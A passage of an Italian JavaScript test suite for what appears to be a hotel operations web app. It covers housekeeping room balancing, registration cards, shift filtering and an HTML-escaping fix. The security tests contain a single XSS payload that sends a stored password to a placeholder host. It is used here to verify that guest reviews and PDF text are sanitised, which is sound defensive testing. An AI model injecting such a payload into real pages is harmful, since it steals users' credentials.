sez('Biancheria: "L\'ho già stampata" e\' un collegamento, non testo');
(function(){
  var vero=_biaOggi,prima=_bia,ph=_biaHotel,pd=_biaDist;
  _biaOggi=function(){return new Date(2026,8,21);};   // lunedi': vigilia del martedi'
  _bia={consumi:[],giri:[]};_biaDist={};_biaHotel='sa';
  var box={innerHTML:''},vg=document.getElementById;
  document.getElementById=function(id){return id==='bia-content'?box:null;};
  try{biaRender();}finally{document.getElementById=vg;_biaOggi=vero;_bia=prima;_biaHotel=ph;_biaDist=pd;}
  ok('il collegamento e\' vero HTML',   /<a href="#" onclick="biaSegnaDistintaFatta\(event\)"/.test(box.innerHTML), true);
  ok('e non compare come testo',       /&lt;a href/.test(box.innerHTML), false);
})();

sez('Fusione: una correzione senza cambiare l\'ordine (mod) arriva lo stesso');
ok('vince la copia corretta altrove (mod piu\' recente)', _qmUnisciRecord([{id:'m',q:5,ts:100,mod:900}],[{id:'m',q:9,ts:100}])[0].q, 5);
ok('senza mod si guarda ts come prima',                   _qmUnisciRecord([{id:'m',q:5,ts:100}],[{id:'m',q:9,ts:100}])[0].q, 9);
ok('la correzione di giacenza non tocca l\'ordine (ts)',  /m\.mod=Date\.now\(\)/.test(String(giacCorreggi))&&!/m\.ts=Date\.now\(\)/.test(String(giacCorreggi)), true);
ok('correggere un reso segna la modifica',                /r\.mod=Date\.now\(\)/.test(String(resiEditQta)), true);

// ── Sicurezza (26/09/2026): i testi scritti da fuori non diventano codice sulla pagina ──
//    Recensioni (le scrive l'ospite), PDF del PMS (il nome con cui si prenota), dati letti
//    dall'AI, data della mail di risposta: tutto finiva in innerHTML così com'era, e un
//    <img onerror=…> sarebbe stato eseguito col lasciapassare della postazione.
sez('Sicurezza: testi esterni senza codice');
var _xss = '<img src=x onerror="fetch(`//x.y/`+localStorage.qm_pass)">';
var _pul = _qmPulisciTesti({ arrivi: [{ ospite: 'Mario ' + _xss, pax: 2 }], data: '26/09' });
ok('AI/PMS: niente < > " ` nei nomi',          /[<>"`]/.test(_pul.arrivi[0].ospite), false);
ok('AI/PMS: il nome resta leggibile',          _pul.arrivi[0].ospite.indexOf('Mario ') === 0, true);
ok('AI/PMS: i numeri restano numeri',          _pul.arrivi[0].pax, 2);
ok('AI/PMS: l\'apostrofo di O\'Neil resta',     _qmPulisciTesti("O'Neil"), "O'Neil");
(function () {
  var tc = { items: [{ str: 'Rossi ' + _xss }, { str: 'DBL' }] }, visto = null;
  // Promesse finte e sincrone: il harness non aspetta quelle vere.
  function T(v) { return { then: function (f) { return T(f(v)); } }; }
  var doc = { getPage: function () { return T({ getTextContent: function () { return T(tc); } }); } };
  _pdfSenzaCodice(doc).getPage(1).then(function (pg) { pg.getTextContent().then(function (t) { visto = t.items.map(function (i) { return i.str; }).join('|'); }); });
  ok('PDF: il testo estratto perde i tag',     /[<>"`]/.test(visto), false);
  ok('PDF: il resto del testo intatto',        /\|DBL$/.test(visto), true);
})();
ok('PDF: ogni PDF passa dal filtro',           /\.then\(_pdfSenzaCodice\)/.test(String(_pdfApri)), true);
ok('Booking: testo positivo protetto',          /_esc\(r\['Recensione positiva'\]\)/.test(String(revRenderList)), true);
ok('Booking: testo negativo protetto',          /_esc\(r\['Recensione negativa'\]\)/.test(String(revRenderList)), true);
ok('Booking: nome e titolo protetti',           /_esc\(r\["Nome dell'ospite"\]\)/.test(String(revRenderList)) && /_esc\(r\['Titolo della recensione'\]\)/.test(String(revRenderList)), true);
ok('Booking: risposta della struttura protetta', /_esc\(replyText/.test(String(revRenderList)) && /_esc\(fullText\)/.test(String(revToggleReply)), true);
ok('Booking: traduzione protetta',              /_esc\(posM\[1\]/.test(String(revTranslate)) && /_esc\(negM\[1\]/.test(String(revTranslate)), true);
ok('Expedia: nome, titolo, testo protetti',     /_esc\(r\['review_by'\]\)/.test(String(revExpRenderList)) && /_esc\(reviewTxt\)/.test(String(revExpRenderList)) && /_esc\(r\['review_title'\]\)/.test(String(revExpRenderList)), true);

// ── Registration Cards: "Stampa selezionate" al posto di "Stampa evidenziate" (27/09/2026) ──
sez('Registration Cards: stampa delle selezionate');
ok('le card nuove/spostate partono selezionate', /_rcSelected=new Set\(sorted\.map\(\(g,i\)=>g\.isNew\|\|g\.roomChanged\?i:-1\)/.test(String(rcRenderCards)), true);
ok('la spunta rispecchia la selezione',          /_rcSelected\.has\(idx\)\?' checked'/.test(String(rcBuildPreview)), true);
ok('il pulsante in alto stampa le selezionate',  /rcPrintSelBtn/.test(String(rcUpdateSelectedBtn)) && /Stampa selezionate \('\+_rcSelected\.size/.test(String(rcUpdateSelectedBtn)), true);
ok('"Stampa evidenziate" non esiste più',        typeof rcPrintHighlighted, 'undefined');

// ── Bilanciamento: "Fatto nel PMS", Piano della settimana, partenze del mese (27/09/2026) ──
//    Tre camere di Matarese che partono tutte lo stesso giorno (G4: 3 contro 0), tre camere
//    delle Altre vuote, stessa tipologia. Oggi e' G2: i soggiorni arrivano G3, spostabili.
sez('Bilanciamento: mosse fatte nel PMS, piano della settimana, mese');
(function () {
  var _piano = pianoData, _nav = pianoNavIdx, _salva = _qmElencoSalva, salvate = [];
  _qmElencoSalva = function (k) { salvate.push(k); return Promise.resolve(true); };
  var base = new Date(); base.setHours(12, 0, 0, 0); base.setDate(base.getDate() - 2);
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(base); d.setDate(base.getDate() + i);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  ['Art 10', 'Art 11', 'Art 12'].forEach(function (r) { G[3].soulart.arrivi.push(r); G[4].soulart.partenze.push(r); });
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [],
                tipi: { 'Art 10': 'AS SUP', 'Art 11': 'AS SUP', 'Art 12': 'AS SUP', 'Art 14': 'AS SUP', 'Art 15': 'AS SUP', 'Art 16': 'AS SUP' } };
  pianoNavIdx = 4;
  localStorage.removeItem(HK_FATTE_KEY); localStorage.removeItem(HK_MESE_KEY);
  var part = function (p, i) { var x = splitSoulart(p.giorni[i].soulart); return (x.m.partenze.length + x.m.cambi.length) + '-' + (x.a.partenze.length + x.a.cambi.length); };
  ok('il caso di prova: G4 e\' 3 contro 0', part(pianoData, 4), '3-0');
  var s = hkSuggestMoves(3, 4), m = s.mosse[0];
  ok('il motore propone uno spostamento', !!m && m.tipo, 'sposta');
  var righe = _hkRigheDaMossa(m, pianoData);
  ok('la mossa diventa una riga con le date vere', righe.length + ' ' + righe[0].da + '>' + righe[0].a + ' ' + righe[0].s, '1 ' + m.from + '>' + m.to + ' ' + G[3].data);
  var f = { id: 'f1', righe: righe };
  var eff = _hkPianoEffettivo(pianoData, [f]);
  ok('segnata come fatta: in attesa del Piano nuovo', eff.esiti.f1, 'attesa');
  ok('i numeri contano gia\' lo spostamento', part(eff.piano, 4), '2-1');
  ok('il Piano caricato non viene toccato', part(pianoData, 4), '3-0');
  var salva = pianoData; pianoData = eff.piano;
  var ancora = hkSuggestMoves(30, null).mosse.filter(function (x) { return x.from === m.from && x.start === m.start; });
  pianoData = salva;
  ok('la stessa mossa non viene riproposta', ancora.length, 0);
  ok('Piano nuovo con lo spostamento: ritrovato', _hkPianoEffettivo(eff.piano, [f]).esiti.f1, 'nelPiano');
  var senza = JSON.parse(JSON.stringify(pianoData));
  [3, 4].forEach(function (i) { ['arrivi', 'partenze'].forEach(function (k) { senza.giorni[i].soulart[k] = senza.giorni[i].soulart[k].filter(function (r) { return r !== m.from; }); }); });
  ok('soggiorno cancellato: lo dice', _hkPianoEffettivo(senza, [f]).esiti.f1, 'sparito');
  ok('soggiorno fuori dalla settimana: scade', _hkPianoEffettivo(pianoData, [{ id: 'f2', righe: [{ da: m.from, a: m.to, s: '01/01/2020', e: null }] }]).esiti.f2, 'fuori');
  // Uno scambio: i due soggiorni partono lo stesso giorno e non vanno confusi.
  var sc = _hkPianoEffettivo(pianoData, [{ id: 'f3', righe: [{ da: 'Art 10', a: 'Art 14', s: G[3].data }, { da: 'Art 11', a: 'Art 15', s: G[3].data }] }]);
  ok('due spostamenti nella stessa mossa', part(sc.piano, 4), '1-2');
  // Scambio fra due soggiorni che arrivano lo stesso giorno (G3) ma partono in giorni
  // diversi: a Piano nuovo caricato, nella camera di partenza c'e' l'ALTRO soggiorno con la
  // stessa data d'arrivo. Deve risultare fatto, non ancora da fare (e applicato al contrario).
  var P2 = JSON.parse(JSON.stringify(pianoData));
  P2.giorni.forEach(function (g) { ['arrivi', 'partenze', 'fermate', 'cambi'].forEach(function (k) { g.soulart[k] = []; }); });
  P2.giorni[3].soulart.arrivi.push('Art 10', 'Art 14'); P2.giorni[4].soulart.partenze.push('Art 10'); P2.giorni[4].soulart.fermate.push('Art 14'); P2.giorni[5].soulart.partenze.push('Art 14');
  var fs = { id: 'sw', righe: [{ da: 'Art 10', a: 'Art 14', s: G[3].data, e: G[4].data }, { da: 'Art 14', a: 'Art 10', s: G[3].data, e: G[5].data }] };
  var dopoSw = _hkPianoEffettivo(P2, [fs]);
  ok('scambio stesso arrivo: prima del Piano nuovo e\' da contare', dopoSw.esiti.sw, 'attesa');
  ok('scambio stesso arrivo: col Piano nuovo risulta fatto', _hkPianoEffettivo(dopoSw.piano, [fs]).esiti.sw, 'nelPiano');
  // Camera d'arrivo occupata nel frattempo: non si conta, si segnala.
  var P3 = JSON.parse(JSON.stringify(pianoData));
  P3.giorni[3].soulart.arrivi.push('Art 14'); P3.giorni[5].soulart.partenze.push('Art 14'); P3.giorni[4].soulart.fermate.push('Art 14');
  var fc = { id: 'cf', righe: [{ da: 'Art 10', a: 'Art 14', s: G[3].data, e: G[4].data }] };
  var rc = _hkPianoEffettivo(P3, [fc]);
  ok('camera d\'arrivo occupata: segnalato', rc.esiti.cf, 'conflitto');
  ok('e i numeri non lo contano', part(rc.piano, 4), part(P3, 4));
  // Mossa gia' fatta nel PMS, con una partenza sull'ultimo giorno del Piano (01/11/2026):
  // quella partenza non ha data e "andava bene" per qualunque riga. Art 7 -> Art 15 (G4-G5)
  // e' gia' in Art 15, ma in Art 7 c'e' un altro soggiorno G4-G6: risultava ancora da fare e
  // si applicava una seconda volta, spostando le partenze di G5 e G6.
  var P4 = JSON.parse(JSON.stringify(pianoData));
  P4.giorni.forEach(function (g) { ['arrivi', 'partenze', 'fermate', 'cambi'].forEach(function (k) { g.soulart[k] = []; }); });
  P4.tipi['Art 7'] = 'AS DLX DP'; P4.tipi['Art 15'] = 'AS DLX DP';
  P4.giorni[3].soulart.arrivi.push('Art 7'); P4.giorni[4].soulart.cambi.push('Art 7'); P4.giorni[5].soulart.fermate.push('Art 7'); P4.giorni[6].soulart.partenze.push('Art 7');
  P4.giorni[4].soulart.arrivi.push('Art 15'); P4.giorni[5].soulart.partenze.push('Art 15');
  var fu = { id: 'fu', righe: [{ da: 'Art 7', a: 'Art 15', s: G[4].data, e: G[5].data },
                               { da: 'Art 15', a: 'Art 7', s: G[3].data, e: G[4].data },
                               { da: 'Art 15', a: 'Art 7', s: G[4].data, e: null }] };
  var ru = _hkPianoEffettivo(P4, [fu]);
  ok('partenza sull\'ultimo giorno: la mossa fatta risulta nel Piano', ru.esiti.fu, 'nelPiano');
  ok('e non si applica una seconda volta (G5)', part(ru.piano, 5), part(P4, 5));
  ok('e non si applica una seconda volta (G6)', part(ru.piano, 6), part(P4, 6));
  // Piano nuovo caricato DOPO la spunta (10/11/2026, era 03/11): il Piano nuovo è la verità.
  // La spunta non si applica più e non si mostra, anche se lo spostamento c'è solo a metà
  // o non si ritrova: niente riquadro "Non risulta / Non trovato nel nuovo Piano".
  var P5 = JSON.parse(JSON.stringify(P2));
  var fp = { id: 'fp', ts: 1000, righe: [{ da: 'Art 10', a: 'Art 15', s: G[3].data, e: G[4].data }, { da: 'Art 14', a: 'Art 16', s: G[3].data, e: G[5].data }] };
  P5.giorni[3].soulart.arrivi = ['Art 15', 'Art 14']; P5.giorni[4].soulart.partenze = ['Art 15'];
  ok('Piano di prima della spunta: fatta a metà si conta ancora', _hkPianoEffettivo(Object.assign({}, P5, { _ts: 500 }), [fp]).esiti.fp, 'attesa');
  var P5n = Object.assign({}, P5, { _ts: 2000 });
  var rp = _hkPianoEffettivo(P5n, [fp]);
  ok('Piano caricato dopo la spunta: la spunta è superata', rp.esiti.fp, 'superata');
  ok('e non si applica (i numeri sono quelli del Piano)', part(rp.piano, 4) + ' ' + part(rp.piano, 5), part(P5, 4) + ' ' + part(P5, 5));
  var Ps = JSON.parse(JSON.stringify(senza)); Ps._ts = 2000;
  ok('anche se il soggiorno non si ritrova', _hkPianoEffettivo(Ps, [Object.assign({ ts: 1000 }, f)]).esiti.f1, 'superata');
  var _es = _hkEsiti, _pv = pianoData;
  _hkEsiti = rp.esiti; pianoData = P5n;
  localStorage.setItem(HK_FATTE_KEY, JSON.stringify([fp]));
  ok('e il riquadro "Già fatti nel PMS" non compare', _hkFatteHtml(), '');
  _hkEsiti = _es; pianoData = _pv; localStorage.removeItem(HK_FATTE_KEY);
  ok('nessuna frase "nel nuovo Piano" rimasta', /nel nuovo Piano/.test(String(_hkFatteHtml)), false);
  // Pulizia: ritrovate e scadute escono dall'elenco, quelle in attesa restano.
  localStorage.setItem(HK_FATTE_KEY, JSON.stringify([{ id: 'a' }, { id: 'b' }, { id: 'c' }, { id: 'd' }]));
  localStorage.setItem(HK_FATTE_KEY, JSON.stringify([{ id: 'a' }, { id: 'b' }, { id: 'c' }, { id: 'd' }, { id: 'e' }]));
  _hkFattePulisci({ a: 'attesa', b: 'nelPiano', c: 'fuori', d: 'sparito', e: 'superata' });
  ok('restano solo quelle da ritrovare', _hkFatte().map(function (x) { return x.id; }).join(), 'a,d');
  localStorage.removeItem(HK_FATTE_KEY);
  // Piano della settimana: una sequenza che porta G4 in pari.
  var ps = hkPianoSettimana(8);
  ok('piano della settimana: almeno un passo', ps.passi.length >= 1, true);
  ok('dopo i passi nessun giorno resta storto', ps.fine.sbilanciati.length, 0);
  ok('il piano non cambia il Piano caricato', part(pianoData, 4), '3-0');
  // Partenze del mese: si registrano i giorni fino a oggi, non quelli dopo.
  var _sto2 = HK_MESE_STORICO; HK_MESE_STORICO = {};   // il caso cade (anche) in novembre 2026
  // Piano stampato ieri (20/12/2026: un Piano più vecchio di ieri non scrive più il registro).
  var pIeri = Object.assign({}, pianoData, { stampato: G[1].data });
  _hkMeseRegistra(pIeri);
  var reg = Object.keys(_hkMeseGrezzo());   // il registro, senza i giorni ricostruiti dai backup
  ok('mese: registrati i giorni fino a oggi', reg.length, 3);
  ok('mese: e salvati sul cloud', salvate.indexOf(HK_MESE_KEY) >= 0, true);
  var n = salvate.length; _hkMeseRegistra(pIeri);
  ok('mese: niente scrittura se non cambia nulla', salvate.length, n);
  HK_MESE_STORICO = _sto2;
  localStorage.setItem(HK_MESE_KEY, JSON.stringify({ '2031-05-01': { m: 5, a: 2 }, '2031-05-02': { m: 3, a: 3 }, '2031-04-30': { m: 9, a: 0 } }));
  var t = _hkMeseTotali(new Date(2031, 4, 15, 12), { giorni: [] });
  ok('mese: somma solo il mese in corso', t.M + '-' + t.A + ' dal ' + t.dal, '8-5 dal 2031-05-01');
  // Il mese intero: ai giorni passati si aggiungono quelli ancora in programma nel Piano.
  var fut = { giorni: [
    { data: '14/05/2031', soulart: { partenze: ['Art 10'], cambi: [], fermate: [], arrivi: [] } },  // passato: gia' registrato, non si ricontano
    { data: '16/05/2031', soulart: { partenze: ['Art 10', 'Art 11'], cambi: ['Art 14'], fermate: [], arrivi: [] } },
    { data: '01/06/2031', soulart: { partenze: ['Art 12'], cambi: [], fermate: [], arrivi: [] } } ] };  // mese dopo
  var t2 = _hkMeseTotali(new Date(2031, 4, 15, 12), fut);
  ok('mese: passati + previsti nel Piano', t2.M + '-' + t2.A + ' · ' + t2.n + ' passati, ' + t2.prev + ' previsti · al ' + t2.al, '10-6 · 2 passati, 1 previsti · al 2031-05-16');
  localStorage.setItem(HK_MESE_KEY, JSON.stringify({ '2026-09-27': { m: 5, a: 7 }, '2026-09-28': { m: 5, a: 8 } }));
  var t3 = _hkMeseTotali(new Date(2026, 8, 28, 12), { giorni: [{ data: '29/09/2026', soulart: { partenze: ['Art 10'], cambi: [], fermate: [], arrivi: [] } }] });
  ok('mese: il 27/09/2026 non si conta (si parte dal 28)', t3.M + '-' + t3.A + ' dal ' + t3.dal, '6-8 dal 2026-09-28');
  localStorage.removeItem(HK_MESE_KEY);
  // A parita' di beneficio, chi e' in credito nel mese riceve meno partenze.
  ok('lo spareggio col mese c\'e\' (sul carico dal 05/12/2026)', /_scMese>0\?\(x\.dC\|\|0\)-\(y\.dC\|\|0\)/.test(String(hkSuggestMoves)), true);
  ok('a vista nascosta non si ridisegna', /nascosta/.test(String(renderRoomDivision)) && /id==='room-division'/.test(String(setView)), true);
  ok('la vista lavora sul Piano con le mosse fatte', /_hkPianoEffettivo\(vero,_hkFatte\(\)\)/.test(String(renderRoomDivision)), true);
  ok('le mosse fatte arrivano dagli altri computer', /HK_FATTE_KEY/.test(String(_qmSyncGiro)) && QM_ELENCHI_CONDIVISI.hasOwnProperty('qm_hk_fatte'), true);
  _qmElencoSalva = _salva; pianoData = _piano; pianoNavIdx = _nav;
})();

// ── Bilanciamento: dalle Altre a una camera di Matarese libera (01/11/2026) ──
// Ven 6/11 a 2 · 5 con Art 5 vuota tutta la settimana: nessuna proposta, perche' il motore
// partiva solo dalle camere di Matarese e un soggiorno delle Altre arrivava da lei solo
// dentro uno scambio.
sez('Bilanciamento: dalle Altre a una camera di Matarese libera');
(function () {
  var _piano = pianoData, _oggi = pianoGetGiornoIdx;
  var base = new Date(); base.setHours(12, 0, 0, 0);
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(base); d.setDate(base.getDate() + i);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  // Altre: Art 14, 15, 17 arrivano G4 e partono G5. Matarese: Art 5 vuota.
  ['Art 14', 'Art 15', 'Art 17'].forEach(function (r) { G[4].soulart.arrivi.push(r); G[5].soulart.partenze.push(r); });
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [],
                tipi: { 'Art 5': 'AS DLX DP', 'Art 14': 'AS DLX DP', 'Art 15': 'AS DLX DP', 'Art 17': 'AS DLX DP' } };
  pianoGetGiornoIdx = function () { return 0; };
  var s = hkSuggestMoves(3, 5), m = s.mosse[0];
  ok('il caso di prova: G5 e\' 0 contro 3', s.giorni[5].pM + '-' + s.giorni[5].pA, '0-3');
  ok('propone di portare un soggiorno delle Altre in Art 5', !!m && m.tipo + ' ' + m.to + ' ' + (MATARESE.has(m.from) ? 'M' : 'A'), 'sposta Art 5 A');
  ok('e la chip lo dice', s.totMosse > 0, true);
  ok('la riga per il PMS va dalle Altre ad Art 5', !!m && new RegExp('^Art 1[457]>Art 5 ' + G[4].data + '$').test(_hkRigheDaMossa(m, pianoData).map(function (r) { return r.da + '>' + r.a + ' ' + r.s; }).join()), true);
  // Mai verso una Junior Suite o una Suite, anche se libera
  pianoData.tipi = { 'Art 1': 'AS DLX DP', 'Art 14': 'AS DLX DP', 'Art 15': 'AS DLX DP', 'Art 17': 'AS DLX DP' };
  ok('mai dentro una camera fissa', hkSuggestMoves(3, 5).totMosse || 0, 0);
  pianoData = _piano; pianoGetGiornoIdx = _oggi;
})();

// ── Operativa HKP: SoulArt e Boutique (ditta esterna) separati (28/09/2026) ──
sez('Operativa HKP: card separate SoulArt / Boutique ditta esterna');
(function () {
  var ck = hkpNCacheKey('sa'), prima = _hkpNdata[ck];
  _hkpNdata[ck] = { 'camere:0_1': 'AM', 'camere:1_1': 'AM', 'camere:22_1': 'BE', 'camere:23_1': 'CD', 'camere:24_2': 'RI/TI' };
  var art = function (row) { return row.name.toUpperCase().startsWith('ART'); };
  var sa = hkpMonthlyCameriereHtml('sa', art, 'al SoulArt', 22);
  var bou = hkpMonthlyCameriereHtml('sa', function (r) { return !art(r); }, 'al Boutique', 11, function (c) { return !HKP_DITTA_ESTERNA.has(c); });
  ok('SoulArt: solo chi ha lavorato nelle Art', /Matarese/.test(sa) && !/Betty|De Masi/.test(sa), true);
  ok('Boutique: la ditta esterna col suo nome', /Betty/.test(bou) && /Rita/.test(bou) && /Tiziana/.test(bou), true);
  ok('Boutique: l\'interna che ha lavorato nelle 200 e\' evidenziata', /De Masi <span[^>]*>interna/.test(bou), true);
  ok('Boutique: la ditta non e\' evidenziata', /Betty <span[^>]*>interna/.test(bou), false);
  var gi = bou.indexOf('Interne che a settembre hanno lavorato nelle 200');
  ok('le interne stanno tutte insieme, sotto la ditta', gi > 0 && bou.indexOf('De Masi') > gi && bou.indexOf('Betty') < gi && bou.indexOf('Rita') < gi, true);
  ok('MA e\' Martina, della ditta', HKP_HW_NAMES.MA + ' ' + HKP_DITTA_ESTERNA.has('MA'), 'Martina true');
  ok('PI e\' Pina, della ditta (non interna nelle 200)', HKP_HW_NAMES.PI + ' ' + HKP_DITTA_ESTERNA.has('PI'), 'Pina true');
  ok('AR e\' Arabella', HKP_HW_NAMES.AR, 'Arabella');
  ok('AB e\' Botta, CA e\' Carola (19/12/2026), interne', HKP_HW_NAMES.AB + ' ' + HKP_HW_NAMES.CA + ' ' + HKP_DITTA_ESTERNA.has('AB') + HKP_DITTA_ESTERNA.has('CA'), 'Botta Carola falsefalse');
  ok('simboli separati per struttura', /symArt:symBou/.test(String(hkpNRenderGrid)) && /sub\('SoulArt · San Liborio'\)/.test(String(hkpNRenderGrid)), true);
  ok('Bilanciamento: interne nelle 200 evidenziate come in Operativa', /HKP_DITTA_ESTERNA\.has\(c\)/.test(String(_renderRoomDivision)), true);
  // San Liborio: interne. Dal 21/09/2026 conta con la SoulArt, prima col Boutique.
  var lib = { name: 'LIBORIO' }, mese = hkpNCurMon, vero = hkpNCurMon;
  hkpNCurMon = function () { return '2026-09'; };
  ok('Liborio il 20/09: ancora Boutique', _hkpAreaSoulArt('sa', lib, 20), false);
  ok('Liborio dal 21/09: SoulArt', _hkpAreaSoulArt('sa', lib, 21), true);
  hkpNCurMon = function () { return '2026-10'; };
  ok('Liborio a ottobre: SoulArt', _hkpAreaSoulArt('sa', lib, 1), true);
  // Clic sulla card → caselle della cameriera nella griglia (04/10/2026). Le caselle di prova
  // stanno nel mese vero (ck): col mese finto di ottobre il controllo passava solo a ottobre.
  hkpNCurMon = vero;
  ok('card di Operativa cliccabili', /data-hkpev="sa\|art\|AM"/.test(sa) || /data-hkpev/.test(hkpMonthlyCameriereHtml('sa', art, 'al SoulArt', 22, null, 'art')), true);
  ok('card del Bilanciamento NON cliccabili', /data-hkpev/.test(hkpMonthlyCameriereHtml('sa', art, 'al SoulArt', 22)), false);
  ok('evidenza = solo colore, mai la selezione (Canc non cancella)', /_hkpNsel/.test(String(_hkpNEvidApplica)) || /_hkpNsel/.test(String(hkpNEvidenzia)), false);
  ok('evidenza rimessa dopo il ridisegno', /_hkpNEvidApplica\(p,tab/.test(String(hkpNRenderGrid)), true);
  ok('le 200 restano Boutique', _hkpAreaSoulArt('sa', { name: '204' }, 15), false);
  hkpNCurMon = function () { return '2026-10'; };
  ok('capienza a ottobre: 23 e 10', _hkpCapienza('sa', true) + '/' + _hkpCapienza('sa', false), '23/10');
  hkpNCurMon = function () { return '2026-09'; };
  ok('capienza a settembre: tutte e due', _hkpCapienza('sa', true), '22 camere, 23 dal 21/9');
  hkpNCurMon = function () { return '2026-08'; };
  ok('capienza ad agosto: 22 e 11', _hkpCapienza('sa', true) + '/' + _hkpCapienza('sa', false), '22/11');
  hkpNCurMon = vero;
  ok('la vista SoulArt si divide in due sezioni', /Boutique 200 · ditta esterna/.test(String(hkpNRenderGrid)) && /HKP_MESE_PASSAGGIO/.test(String(hkpNRenderGrid)), true);
  // San Liborio mostrato nel riquadro ART 8–9 / 13–21 (04/10/2026), ma salvato sempre in riga 32
  var vis = hkpNRigheVista('sa', 'camere'), nomi = vis.map(function (r) { return r.name; });
  var lv = vis.filter(function (r) { return r.name === 'LIBORIO'; })[0];
  ok('Liborio subito dopo ART 21', nomi[nomi.indexOf('ART 21') + 1], 'LIBORIO');
  ok('Liborio nel riquadro delle ART 8-9', /ART 8–9/.test(lv.grp) && /San Liborio/.test(lv.grp), true);
  ok('Liborio salvato sempre in riga 32', lv.ri, 32);
  ok('le 200 tengono le loro righe', vis.filter(function (r) { return r.name === '201'; })[0].ri + '/' + vis.filter(function (r) { return r.name === '211'; })[0].ri, '22/31');
  ok('nessuna camera persa o doppia', vis.map(function (r) { return r.ri; }).sort(function (a, b) { return a - b; }).join(','), hkpNGetRows('sa', 'camere').map(function (_, i) { return i; }).join(','));
  ok('il primo riquadro Boutique e\' il 201', vis.filter(function (r) { return r.isFirst; }).map(function (r) { return r.name; }).join(','), 'ART 01,ART 08,201');
  ok('aree comuni: ordine invariato', hkpNRigheVista('sa', 'aree').every(function (r, k) { return r.ri === k; }), true);
  ok('griglia e stampa usano la vista', /hkpNRigheVista/.test(String(hkpNRenderGrid)) && /hkpNRigheVista/.test(String(hkpNPrint)) && /data-vi/.test(String(hkpNKey)), true);
  _hkpNdata[ck] = prima;
})();

// ── Stato del sistema: "Compass aperto, ma senza nessuno" solo se il salvataggio automatico e' recente (28/09/2026) ──
sez('Stato del sistema: postazioni aperte senza nessuno');
(function () {
  var ora = 1e12, altre = [
    { nome: 'Reception QM', ts: ora - 5 * 60000, tocco: false },
    { nome: 'Mio Smartphone', ts: ora - 5 * 3600000, tocco: false },
    { nome: 'Reception Colleghi', ts: ora - 60000, tocco: true }];
  ok('solo chi ha salvato da solo di recente', _qmAperteOra(altre, ora).map(function (x) { return x.nome; }).join(), 'Reception QM');
  ok('lo Stato del sistema usa il filtro', /_qmAperteOra\(altre,Date\.now\(\)\)/.test(String(qmRenderStatoSistema)), true);
})();

// ── Stato del sistema: i dati ricavati da soli non contano come "salvataggio altrove" (28/09/2026) ──
sez('Stato del sistema: i dati ricavati non firmano il registro');
ok('Report pulizie (ricavato dal Piano) non firma', QM_AGG_DERIVATE.has('qm_pulData') && QM_AGG_DERIVATE.has('qm_hk_soul') && QM_AGG_DERIVATE.has('qm_hk_mese'), true);
ok('il Piano invece si', QM_AGG_DERIVATE.has('qm_piano'), false);
ok('la firma salta i dati ricavati', /QM_AGG_DERIVATE\.has\(key\)\)return/.test(String(_qmSegnaAggiornamento)), true);
ok('il Report pulizie si riscrive solo se cambia', /if\(localStorage\.getItem\('qm_pulData'\)!==j\)\{[\s\S]{0,90}kvSetSeDiverso\('qm_pulData',j\)/.test(String(hkpDeriveFromPiano)), true);

// ── Turno: Grasso E. (Amministrazione) non si elabora (02/10/2026) ──
sez('Turno: persone escluse dall\'elaborazione');
ok('Grasso esclusa in ogni forma', ['Grasso E.', 'GRASSO', 'Grasso Elena', 'grasso e'].every(_turnoEscluso), true);
ok('nessun altro escluso per sbaglio', ['Grassi M.', 'Ingrasso L.', 'Matarese A.', 'Extra Grassa'].some(_turnoEscluso), false);
(function () {
  var d = _turniSenzaEsclusi({ giorni: [{ shifts: { 'Grasso E.': '9-17', 'Maddaloni M.': 'AC' } }] });
  ok('tolta dai turni caricati, gli altri restano', Object.keys(d.giorni[0].shifts).join(), 'Maddaloni M.');
  // 25/11/2026: messa da parte, non buttata — Presenze Cascione compila la sua riga dal planning.
  ok('Grasso messa da parte col suo turno', JSON.stringify(d.giorni[0].esclusi), '{"Grasso E.":"9-17"}');
  var v = turniVoceStorico({ giorni: [{ date: new Date(2026, 10, 2, 12), shifts: { 'Maddaloni M.': 'AC' }, esclusi: { 'Grasso E.': '9-17' } }, { date: new Date(2026, 10, 3, 12), shifts: { 'Maddaloni M.': 'R' } }] });
  ok('in archivio il messo da parte resta', JSON.stringify(v.giorni[0].esclusi), '{"Grasso E.":"9-17"}');
  ok('un giorno senza esclusi resta com\'era', 'esclusi' in v.giorni[1], false);
  var ar = turniRipuliArchivio({ '2026-11-02': { ts: 5, giorni: v.giorni } });
  ok('ripulendo l\'archivio il messo da parte resta', JSON.stringify(ar['2026-11-02'].giorni[0].esclusi), '{"Grasso E.":"9-17"}');
  ok('il planning chiede all\'AI anche Grasso', /compresa Grasso/.test(String(handleTurniFile)), true);
})();
ok('ogni caricamento passa dal filtro', /_turniSenzaEsclusi\(data\)/.test(String(loadWeekData)), true);

// ── Turno Housekeeping: "Extra" della ditta → "Ditta", Rob e Anu interne (02/10/2026) ──
sez('Turno: Extra → Ditta, Roberta e Anushka');
ok('Extra Rob diventa Roberta', _turnoNomeHK('Extra Rob') + ' / ' + _turnoNomeHK('EXTRA ROBERTA'), 'Roberta / Roberta');
ok('Extra Anu diventa Anushka', _turnoNomeHK('Extra Anu') + ' / ' + _turnoNomeHK('extra anushka'), 'Anushka / Anushka');
ok('le altre extra HK sono della ditta', _turnoNomeHK('Extra Maria'), 'Ditta Maria');
ok('gli extra della reception restano', _turnoNomeHK('Extra Night') + ' / ' + _turnoNomeHK('Extra Angelica'), 'Extra Night / Extra Angelica');
ok('i nomi normali restano', _turnoNomeHK('Matarese A.'), 'Matarese A.');
(function () {
